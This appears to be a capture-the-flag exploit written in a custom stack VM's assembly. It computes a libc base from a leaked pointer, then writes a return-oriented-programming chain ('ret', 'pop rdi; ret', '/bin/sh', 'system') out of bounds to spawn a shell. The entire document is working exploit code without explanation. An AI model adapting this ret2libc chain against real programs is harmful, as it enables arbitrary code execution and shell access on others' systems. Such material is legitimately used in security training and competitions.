start:
  push 0x440
  load 0
  push 0x04
  load 1
  div 1
  store 0
  load 1
  push 0
  load 0
  sub 1
  push 1
  load 1
loop:
  pop
  sub 1
  jnz loop
  load 3
  load 0
  push 0x2a1ca
  load 1
  sub 1
  store 0
  load 2
  pop
  pop
  pop
  pop
  pop
  pop
  pop
  pop

  store 2
  load 0
  push 0x000000000002882f ; : ret
  load 1
  add 1
  store 0
  store 3

  store 2
  load 0
  push 0x000000000010f78b ; : pop rdi ; ret
  load 1
  add 1
  store 0
  store 3

  store 2
  load 0
  push 0x1cb42f ; /bin/sh
  load 1
  add 1
  store 0
  store 3

  store 2
  load 0
  push 0x58750 ; system
  load 1
  add 1
  store 0
  store 3

  halt
